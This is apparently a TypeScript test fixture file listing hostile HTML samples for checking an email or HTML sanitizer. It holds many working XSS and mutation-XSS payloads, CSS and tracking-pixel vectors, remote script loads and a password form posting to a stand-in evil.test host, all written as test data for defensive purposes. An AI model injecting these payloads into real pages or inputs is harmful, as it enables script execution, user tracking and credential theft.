/**
 * Synthetic hostile HTML corpus: well-known XSS, mXSS and email-tracking
 * vectors. All hosts are reserved names (example.com/.org, *.test, *.invalid).
 */

export interface HostileFixture {
  name: string;
  html: string;
  /** Remote image sources the sanitizer must count as blocked. */
  blockedRemote?: number;
  /** Visible text that must survive (benign content around the payload). */
  keepsText?: string[];
  /** Text that must not survive as text either (e.g. script bodies). */
  dropsText?: string[];
}

const NUL = String.fromCharCode(0);

export const HOSTILE_FIXTURES: HostileFixture[] = [
  // ------------------------------------------------------------ scripts
  {
    name: 'plain script',
    html: '<p>Hello</p><script>alert(1)</script>',
    keepsText: ['Hello'],
    dropsText: ['alert(1)'],
  },
  {
    name: 'script uppercase',
    html: '<SCRIPT SRC=https://evil.test/x.js></SCRIPT><p>ok</p>',
    keepsText: ['ok'],
  },
  {
    name: 'script with attributes split',
    html: '<script\ntype="text/javascript">alert(1)</script\n>',
    dropsText: ['alert'],
  },
  { name: 'script in attribute-looking text', html: '<p title="<script>alert(1)</script>">t</p>' },
  { name: 'nested script fragments', html: '<scr<script>ipt>alert(1)</scr</script>ipt>' },
  {
    name: 'script in head',
    html: '<html><head><script>alert(1)</script></head><body>B</body></html>',
    keepsText: ['B'],
    dropsText: ['alert'],
  },
  {
    name: 'script after body',
    html: '<body>x</body><script>alert(1)</script>',
    dropsText: ['alert'],
  },
  { name: 'script with NUL', html: `<scr${NUL}ipt>alert(1)</scr${NUL}ipt>` },
  { name: 'unterminated script', html: '<p>a</p><script>alert(1)', dropsText: ['alert'] },
  {
    name: 'script inside table',
    html: '<table><tr><td><script>alert(1)</script>cell</td></tr></table>',
    keepsText: ['cell'],
    dropsText: ['alert'],
  },

  // ---------------------------------------------------- event handlers
  { name: 'img onerror', html: '<img src=x onerror=alert(1)>' },
  { name: 'img onerror no quotes slash', html: '<img/src/onerror=alert(1)>' },
  { name: 'body onload', html: '<body onload=alert(1)><p>x</p></body>' },
  {
    name: 'div onmouseover',
    html: '<div onmouseover="alert(1)" style="width:100%;height:100%">hover</div>',
    keepsText: ['hover'],
  },
  {
    name: 'handler with newline',
    html: '<a href="https://example.com/" on\nclick="alert(1)">x</a>',
  },
  { name: 'handler uppercase', html: '<p ONCLICK="alert(1)">p</p>' },
  {
    name: 'details ontoggle',
    html: '<details open ontoggle=alert(1)><summary>s</summary>d</details>',
  },
  { name: 'video onerror', html: '<video><source onerror="alert(1)"></video>' },
  { name: 'marquee onstart', html: '<marquee onstart=alert(1)>m</marquee>' },
  { name: 'input autofocus onfocus', html: '<input autofocus onfocus=alert(1)>' },

  // ------------------------------------------------ javascript: links
  { name: 'javascript href', html: '<a href="javascript:alert(1)">x</a>' },
  { name: 'javascript href uppercase', html: '<a href="JaVaScRiPt:alert(1)">x</a>' },
  { name: 'javascript href leading space', html: '<a href="  javascript:alert(1)">x</a>' },
  { name: 'javascript href tab', html: '<a href="java\tscript:alert(1)">x</a>' },
  { name: 'javascript href entity tab', html: '<a href="jav&#x09;ascript:alert(1)">x</a>' },
  { name: 'javascript href entity newline', html: '<a href="jav&#x0A;ascript:alert(1)">x</a>' },
  {
    name: 'javascript href decimal entities',
    html: '<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1)">x</a>',
  },
  {
    name: 'javascript href hex entities no semicolon',
    html: '<a href="&#x6A&#x61&#x76&#x61&#x73&#x63&#x72&#x69&#x70&#x74&#x3A;alert(1)">x</a>',
  },
  {
    name: 'javascript href padded entities',
    html: '<a href="&#0000106&#0000097&#0000118&#0000097&#0000115&#0000099&#0000114&#0000105&#0000112&#0000116&#0000058alert(1)">x</a>',
  },
  { name: 'javascript href colon entity', html: '<a href="javascript&colon;alert(1)">x</a>' },
  { name: 'javascript href NUL', html: `<a href="java${NUL}script:alert(1)">x</a>` },
  {
    name: 'javascript href control char prefix',
    html: '<a href="&#x01;javascript:alert(1)">x</a>',
  },
  { name: 'vbscript href', html: '<a href="vbscript:msgbox(1)">x</a>' },
  {
    name: 'data html href',
    html: '<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">x</a>',
  },
  { name: 'file href', html: '<a href="file:///etc/passwd">x</a>' },
  { name: 'blob href', html: '<a href="blob:https://example.com/uuid">x</a>' },
  {
    name: 'unknown scheme href',
    html: '<a href="ms-settings:privacy">x</a><a href="intent://x#Intent;end">y</a>',
  },
  {
    name: 'relative href resolves to app origin',
    html: '<a href="/api/v1/messages/delete">x</a><a href="../logout">y</a>',
  },
  { name: 'protocol-relative href', html: '<a href="//evil.test/x">x</a>' },
  { name: 'fragment href', html: '<a href="#top">top</a>' },
  {
    name: 'target blank and window.opener',
    html: '<a href="https://example.com/" target="_blank" rel="opener">x</a>',
  },
  {
    name: 'ping tracking',
    html: '<a href="https://example.com/" ping="https://tracker.test/ping">x</a>',
  },
  {
    name: 'area href javascript',
    html: '<map name=m><area href="javascript:alert(1)" shape=rect coords=0,0,10,10></map>',
  },
  {
    name: 'form action javascript',
    html: '<form action="javascript:alert(1)"><button>go</button></form>',
  },
  { name: 'button formaction', html: '<button formaction="javascript:alert(1)">x</button>' },

  // ------------------------------------------------------ svg / mathml
  { name: 'svg onload', html: '<svg onload=alert(1)>' },
  { name: 'svg script', html: '<svg><script>alert(1)</script></svg>', dropsText: ['alert'] },
  {
    name: 'svg xlink href',
    html: '<svg><a xlink:href="javascript:alert(1)"><text x=20 y=20>XSS</text></a></svg>',
  },
  {
    name: 'svg animate href',
    html: '<svg><a><animate attributeName=href values=javascript:alert(1) /><text x=20 y=20>X</text></a></svg>',
  },
  { name: 'svg use external', html: '<svg><use href="https://evil.test/sprite.svg#x"/></svg>' },
  {
    name: 'svg foreignObject',
    html: '<svg><foreignObject><iframe src="javascript:alert(1)"></iframe></foreignObject></svg>',
  },
  { name: 'svg style breakout', html: '<svg><style><img src=x onerror=alert(1)></style></svg>' },
  { name: 'math href', html: '<math href="javascript:alert(1)">CLICK</math>' },
  {
    name: 'math mtext mglyph mxss',
    html: '<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>',
  },
  {
    name: 'math annotation-xml',
    html: '<math><annotation-xml encoding="text/html"><img src=x onerror=alert(1)></annotation-xml></math>',
  },
  {
    name: 'svg desc html integration point',
    html: '<svg><desc><img src=x onerror=alert(1)></desc></svg>',
  },
  {
    name: 'namespace confusion form math',
    html: '<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert(1)>',
  },
  {
    name: 'namespace confusion svg p',
    html: '<svg></p><style><a id="</style><img src=1 onerror=alert(1)>">',
  },
  {
    name: 'xml namespace attributes',
    html: '<p xmlns:x="https://evil.test" x:onclick="alert(1)">p</p>',
  },

  // ------------------------------------------------------------- CSS
  {
    name: 'style block import',
    html: '<style>@import url("https://evil.test/x.css");</style><p>t</p>',
    keepsText: ['t'],
  },
  {
    name: 'style block url',
    html: '<style>body{background:url(https://tracker.test/open.gif)}</style><p>t</p>',
  },
  {
    name: 'style escaped url',
    html: '<style>body{background:u\\72l(https://tracker.test/x)}</style>',
  },
  {
    name: 'inline style url',
    html: '<div style="background:url(https://tracker.test/open.gif)">x</div>',
  },
  {
    name: 'inline style escaped url',
    html: '<div style="background-image:u\\72l(https://tracker.test/x)">x</div>',
  },
  {
    name: 'inline style comment split url',
    html: '<div style="background:u/**/rl(https://tracker.test/x)">x</div>',
  },
  {
    name: 'inline style entity url',
    html: '<div style="background:&#117;rl(https://tracker.test/x)">x</div>',
  },
  {
    name: 'inline style url uppercase spaced',
    html: '<div style="background: URL ( \'https://tracker.test/x\' )">x</div>',
  },
  {
    name: 'inline style image-set',
    html: '<div style="background-image:image-set(\'https://tracker.test/x\' 1x)">x</div>',
  },
  { name: 'inline style expression', html: '<div style="width:expression(alert(1))">x</div>' },
  {
    name: 'inline style escaped expression',
    html: '<div style="width:exp\\72ession(alert(1))">x</div>',
  },
  { name: 'inline style behavior', html: '<div style="behavior:url(x.htc)">x</div>' },
  {
    name: 'inline style moz-binding',
    html: '<div style="-moz-binding:url(https://evil.test/x.xml#x)">x</div>',
  },
  {
    name: 'inline style position fixed overlay',
    html: '<div style="position:fixed;top:0;left:0;width:100%;height:100%;z-index:2147483647;background:#fff">Your session expired</div>',
    keepsText: ['Your session expired'],
  },
  {
    name: 'inline style position absolute',
    html: '<div style="position:absolute;top:-500px">x</div>',
  },
  { name: 'inline style sticky', html: '<div style="position:sticky;top:0">x</div>' },
  {
    name: 'inline style negative margin',
    html: '<div style="margin-top:-10000px;margin-left:-9999px">x</div>',
  },
  {
    name: 'inline style transform',
    html: '<div style="transform:translate(-100px,-100px) scale(50)">x</div>',
  },
  {
    name: 'inline style font-face',
    html: '<div style="font-family:\'Evil\';src:url(https://evil.test/font.woff)">x</div>',
  },
  {
    name: 'inline style custom property',
    html: '<div style="--x:url(https://tracker.test/x);background:var(--x)">x</div>',
  },
  {
    name: 'inline style list-style-image',
    html: '<ul style="list-style-image:url(https://tracker.test/x)"><li>i</li></ul>',
  },
  {
    name: 'inline style border-image',
    html: '<div style="border-image:url(https://tracker.test/x) 30 round">x</div>',
  },
  {
    name: 'inline style content attr',
    html: '<div style="content:url(https://tracker.test/x)">x</div>',
  },
  {
    name: 'inline style unclosed',
    html: '<div style="color:red;background:url(https://tracker.test/x">x</div>',
  },
  {
    name: 'inline style breaking attribute',
    html: '<div style="color:red&quot; onclick=&quot;alert(1)">x</div>',
  },
  { name: 'link stylesheet', html: '<link rel=stylesheet href="https://evil.test/x.css"><p>t</p>' },
  {
    name: 'remote web font in style block',
    html: '<style>@font-face{font-family:x;src:url(https://fonts.example.com/x.woff2)}</style><p style="font-family:x">t</p>',
  },
  {
    name: 'css import in inline style',
    html: '<div style="@import \'https://evil.test/x.css\';color:red">x</div>',
  },

  // ------------------------------------------------ resources / tracking
  {
    name: 'tracking pixel',
    html: '<p>Hi</p><img src="https://tracker.test/open?id=123" width="1" height="1" alt="">',
    blockedRemote: 1,
    keepsText: ['Hi'],
  },
  {
    name: 'http image',
    html: '<img src="http://images.example.com/logo.png" alt="Logo">',
    blockedRemote: 1,
  },
  { name: 'protocol relative image', html: '<img src="//tracker.test/p.gif">', blockedRemote: 1 },
  {
    name: 'srcset tracking',
    html: '<img srcset="https://tracker.test/a.png 1x, https://tracker.test/b.png 2x" alt="a">',
  },
  {
    name: 'lazy data-src',
    html: '<img data-src="https://tracker.test/lazy.png" loading="lazy" alt="l">',
  },
  {
    name: 'lowsrc dynsrc',
    html: '<img lowsrc="https://tracker.test/l.png" dynsrc="https://tracker.test/d.avi">',
  },
  {
    name: 'background attribute table',
    html: '<table background="https://tracker.test/bg.png"><tr><td background="https://tracker.test/td.png">c</td></tr></table>',
    keepsText: ['c'],
  },
  { name: 'body background', html: '<body background="https://tracker.test/bg.png">b</body>' },
  { name: 'input image', html: '<input type="image" src="https://tracker.test/i.png">' },
  {
    name: 'picture source',
    html: '<picture><source srcset="https://tracker.test/s.webp"><img src="https://tracker.test/i.png" alt="p"></picture>',
    blockedRemote: 1,
  },
  {
    name: 'video poster',
    html: '<video poster="https://tracker.test/poster.png" src="https://tracker.test/v.mp4"></video>',
  },
  {
    name: 'audio source',
    html: '<audio autoplay><source src="https://tracker.test/a.mp3"></audio>',
  },
  {
    name: 'object data',
    html: '<object data="https://evil.test/x.swf" type="application/x-shockwave-flash"></object>',
  },
  { name: 'embed src', html: '<embed src="https://evil.test/x.swf">' },
  { name: 'applet', html: '<applet code="Evil.class" codebase="https://evil.test/"></applet>' },
  { name: 'iframe src', html: '<iframe src="https://evil.test/"></iframe>' },
  { name: 'iframe srcdoc', html: '<iframe srcdoc="<script>alert(1)</script>"></iframe>' },
  { name: 'frameset', html: '<frameset><frame src="https://evil.test/"></frameset>' },
  { name: 'meta refresh', html: '<meta http-equiv="refresh" content="0;url=https://evil.test/">' },
  {
    name: 'meta refresh in body',
    html: '<p>a</p><meta http-equiv="refresh" content="0;url=javascript:alert(1)"><p>b</p>',
    keepsText: ['a', 'b'],
  },
  { name: 'base hijack', html: '<base href="https://evil.test/"><a href="/login">login</a>' },
  {
    name: 'link prefetch',
    html: '<link rel="prefetch" href="https://tracker.test/p"><link rel="dns-prefetch" href="//tracker.test">',
  },
  {
    name: 'img data svg',
    html: '<img src="data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+">',
  },
  { name: 'img data html', html: '<img src="data:text/html,<script>alert(1)</script>">' },
  { name: 'img javascript src', html: '<img src="javascript:alert(1)">' },
  {
    name: 'img fake png data',
    html: '<img src="data:image/png;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">',
  },
  { name: 'img unknown cid', html: '<img src="cid:not-supplied@example.com" alt="missing">' },
  { name: 'img file src', html: '<img src="file:///C:/Windows/win.ini">' },
  { name: 'img relative src', html: '<img src="/api/v1/avatar">' },
  {
    name: 'usemap ismap',
    html: '<img usemap="#m" ismap alt="x"><map name="m"><area href="https://example.com/"></map>',
  },
  { name: 'xml stylesheet PI', html: '<?xml-stylesheet href="https://evil.test/x.xsl"?><p>t</p>' },

  // ------------------------------------------------ forms / phishing
  {
    name: 'credential form',
    html: '<form action="https://evil.test/steal" method="post"><input name="password" type="password"><button>Sign in</button></form><p>after</p>',
    keepsText: ['after'],
  },
  {
    name: 'select textarea',
    html: '<select><option>a</option></select><textarea>secret</textarea>',
  },
  { name: 'dialog', html: '<dialog open>Fake system dialog</dialog>' },
  { name: 'isindex', html: '<isindex action="javascript:alert(1)" type=image>' },
  { name: 'keygen', html: '<keygen autofocus onfocus=alert(1)>' },

  // ----------------------------------------------------- mXSS / parsing
  {
    name: 'noscript breakout',
    html: '<noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript>',
  },
  { name: 'title breakout', html: '<title><img src=x onerror=alert(1)></title>' },
  { name: 'textarea breakout', html: '<textarea><img src=x onerror=alert(1)></textarea>' },
  { name: 'xmp breakout', html: '<xmp><img src=x onerror=alert(1)></xmp>' },
  { name: 'noembed breakout', html: '<noembed><img src=x onerror=alert(1)></noembed>' },
  { name: 'noframes breakout', html: '<noframes><img src=x onerror=alert(1)></noframes>' },
  { name: 'iframe text breakout', html: '<iframe><img src=x onerror=alert(1)></iframe>' },
  { name: 'plaintext', html: '<plaintext><img src=x onerror=alert(1)>' },
  { name: 'template content', html: '<template><img src=x onerror=alert(1)></template>' },
  { name: 'comment breakout', html: '<!-- --!><img src=x onerror=alert(1)> -->' },
  {
    name: 'comment with conditional',
    html: '<!--[if gte mso 9]><img src="https://tracker.test/mso.png"><![endif]--><p>t</p>',
  },
  {
    name: 'downlevel revealed conditional',
    html: '<![if !mso]><img src="https://tracker.test/x.png"><![endif]>',
    blockedRemote: 1,
  },
  { name: 'CDATA', html: '<![CDATA[<img src=x onerror=alert(1)>]]>' },
  { name: 'CDATA in svg', html: '<svg><![CDATA[</svg><img src=x onerror=alert(1)>]]></svg>' },
  {
    name: 'unclosed attribute quote',
    html: '<a href="https://example.com/ title=x>click</a><img src=x onerror=alert(1)>',
  },
  { name: 'backtick attribute', html: '<img src=`x` onerror=`alert(1)`>' },
  { name: 'attribute without space', html: '<img src="x"onerror="alert(1)">' },
  { name: 'slash separator', html: '<img/onerror="alert(1)"src=x>' },
  { name: 'misnested formatting', html: '<b><i><a href="https://example.com/"><p>x</b>y</i>z</a>' },
  {
    name: 'table foster parenting',
    html: '<table><img src=x onerror=alert(1)><tr><td>c</td></tr></table>',
  },
  {
    name: 'nested anchors',
    html: '<a href="https://example.com/a"><a href="javascript:alert(1)">x</a></a>',
  },
  {
    name: 'select style mxss',
    html: '<select><style></select><img src=x onerror=alert(1)></style></select>',
  },
  {
    name: 'style attribute entity breakout',
    html: '<p style="&lt;/p&gt;&lt;img src=x onerror=alert(1)&gt;">p</p>',
  },
  { name: 'double encoded entities', html: '<a href="&amp;#106;avascript:alert(1)">x</a>' },
  { name: 'utf7 style', html: '+ADw-script+AD4-alert(1)+ADw-/script+AD4-' },
  {
    name: 'html in alt',
    html: '<img alt="<script>alert(1)</script>" src="https://tracker.test/x">',
    blockedRemote: 1,
  },
  {
    name: 'null bytes everywhere',
    html: `<im${NUL}g s${NUL}rc=x on${NUL}error=alert(1)><p>a${NUL}b</p>`,
  },
  { name: 'bidi override in link text', html: '<a href="https://example.com/">\u202Egnp.exe</a>' },
  { name: 'unicode escapes in tag', html: '<\u0073cript>alert(1)</\u0073cript>' },
  { name: 'fullwidth script', html: '\uFF1Cscript\uFF1Ealert(1)\uFF1C/script\uFF1E' },
  { name: 'is attribute', html: '<p is="evil-element">x</p>' },
  {
    name: 'id and class clobbering',
    html: '<a id="location" name="cookie" class="x" href="https://example.com/">x</a>',
  },
  { name: 'popover', html: '<div popover id=p>x</div><button popovertarget=p>b</button>' },
  { name: 'contenteditable', html: '<div contenteditable autofocus tabindex=1>x</div>' },
  { name: 'portal', html: '<portal src="https://evil.test/"></portal>' },
  {
    name: 'object in table',
    html: '<table><tr><td><object data="https://evil.test/x"></object></td></tr></table>',
  },
  {
    name: 'html with doctype and head meta',
    html: '<!DOCTYPE html><html><head><meta charset="utf-8"><base href="https://evil.test/"><title>t</title></head><body><p>body</p></body></html>',
    keepsText: ['body'],
  },
  {
    name: 'deep nesting',
    html: `${'<div>'.repeat(5000)}deep${'</div>'.repeat(5000)}`,
    keepsText: ['deep'],
  },
  {
    name: 'deep table nesting',
    html: `${'<table><tr><td>'.repeat(400)}cell${'</td></tr></table>'.repeat(400)}`,
    keepsText: ['cell'],
  },
  { name: 'many anchors', html: '<a href="https://example.com/">x</a>'.repeat(3000) },
  { name: 'long attribute', html: `<p title="${'a'.repeat(200_000)}">t</p>` },
  {
    name: 'gmail style quote',
    html: '<div>Thanks!</div><div class="gmail_quote"><div class="gmail_attr">On Mon, Jan 5, 2026 at 9:00 AM Ann &lt;ann@example.com&gt; wrote:<br></div><blockquote class="gmail_quote">Earlier text <img src="https://tracker.test/q.png"></blockquote></div>',
    blockedRemote: 1,
    keepsText: ['Thanks!'],
  },
  {
    name: 'outlook reply header',
    html: '<div>New</div><div id="appendonsend"></div><hr><div id="divRplyFwdMsg"><b>From:</b> Bob</div><div>old body</div>',
    keepsText: ['New'],
  },
  {
    name: 'preheader padding',
    html: '<div style="display:none;max-height:0;overflow:hidden">Preview &zwnj;&nbsp;&zwnj;&nbsp;&zwnj;&nbsp;</div><p>Content</p>',
    keepsText: ['Content'],
  },
];
